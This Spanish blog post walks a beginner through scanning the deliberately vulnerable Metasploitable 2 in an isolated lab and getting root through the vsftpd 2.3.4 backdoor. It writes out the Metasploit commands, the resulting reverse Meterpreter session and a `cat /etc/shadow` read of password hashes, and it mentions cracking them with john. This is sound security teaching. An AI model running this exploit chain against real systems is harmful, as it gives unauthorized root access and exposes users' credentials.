---
title: "Aprendiendo Kali: mi primer root (y casi meto una víctima en mi WiFi)"
seo_title: "Mi primer root con Kali Linux en Metasploitable"
date: 2026-12-16T19:15:01+01:00
draft: false
description: "Monto mi primera máquina vulnerable a propósito, la escaneo y entro como administrador por un fallo de 2011. Todo en un laboratorio aislado."
tags: ["linux", "seguridad"]
series: ["Aprendiendo Kali"]
hook: "Mi primera víctima, y casi la meto en mi WiFi. Acabo de administrador."
cover:
  image: "/img/portadas/aprendiendo-kali-root.webp"
  alt: "Portada: Aprendiendo Kali, mi primer root"
  hiddenInSingle: true
---

Hasta ahora solo tenía Kali, mi atacante. Le faltaba a quién atacar.

## La víctima

Me bajo **Metasploitable 2**: un Linux con fallos de seguridad metidos a propósito, hecho para practicar. La creo en VirtualBox y, antes de encenderla, la pongo en la misma red aislada donde vive Kali.

Y aquí viene el primer tropiezo, de los que de verdad importan:

{{< captura src="/img/blog/aprendiendo-kali-2/casi-wifi.svg" alt="Al crear la máquina, VirtualBox la puso en Adaptador puente (mi WiFi) en vez de en la red interna aislada" >}}

Sin querer la dejé en **Adaptador puente**, conectada a mi WiFi de verdad. Una máquina llena de agujeros, al alcance de cualquiera en casa. Por suerte estaba apagada; la corrijo antes de arrancarla:

```bash
VBoxManage modifyvm metasploitable2 --nic1 intnet --intnet1 lab-aislada
```

La enciendo, le pongo su número (`10.10.10.20`, a mano, porque este Linux es tan viejo que ni conoce `nmcli`) y compruebo que Kali le llega:

```bash
ping -c 3 10.10.10.20
```

## Escanearla

Con la lección anterior ya sabía abrir una puerta. Ahora tocaba ver cuántas tenía esta:

```bash
nmap -n -sV 10.10.10.20
```

De las 1000 puertas más habituales, **23 estaban abiertas**. En mi propio servidor de prueba de la lección anterior solo había una.

{{< captura src="/img/blog/aprendiendo-kali-2/puertas.svg" alt="23 puertas abiertas en la víctima; destacan la 21 (ftp), la 23 (telnet) y la 1524 (bindshell root)" >}}

`nmap` no dice cuáles son peligrosas, solo qué hay detrás de cada una. Eso se busca aparte:

```bash
searchsploit vsftpd 2.3.4
```

```text
vsftpd 2.3.4 - Backdoor Command Execution              | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit) | unix/remote/17491.rb
```

Esa versión exacta del servidor FTP tiene una puerta trasera: alguien la coló en la descarga oficial del programa en 2011. Y ahí sigue, en mi víctima de práctica.

## Entrar

Con **Metasploit**, la herramienta que trae esos exploits ya listos para usar:

```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.10.10.20
set LHOST 10.10.10.10
run
```

```text
Kali                                    Víctima (puerta 21, FTP)
  │  usuario con el truco  ─────────────>  │
  │                                        │ el truco abre otra puerta
  │  <───────── consola de root ────────── │
```

```text
[+] Backdoor has been spawned!
[*] Meterpreter session 1 opened (10.10.10.10:4444 -> 10.10.10.20:36661)
meterpreter > getuid
Server username: root
```

**Root, a la primera.** Sin usuario normal de por medio, sin contraseña. Una versión vieja de un solo programa me ha dado el control completo de la máquina.

Para comprobarlo, miro el fichero donde Linux guarda las claves de todos los usuarios, algo que un usuario normal nunca puede leer:

```bash
shell
cat /etc/shadow
```

Y ahí estaban, cifradas, las de `root`, `msfadmin` y el resto. El camino completo de esta lección: **ver qué hay → buscar si tiene fallos → explotarlo → root**. Es, en miniatura, lo que hace un auditor de seguridad de verdad.

## Lo que viene

Probar otra de las 22 puertas que quedan, o intentar romper alguna de esas claves cifradas con `john`.
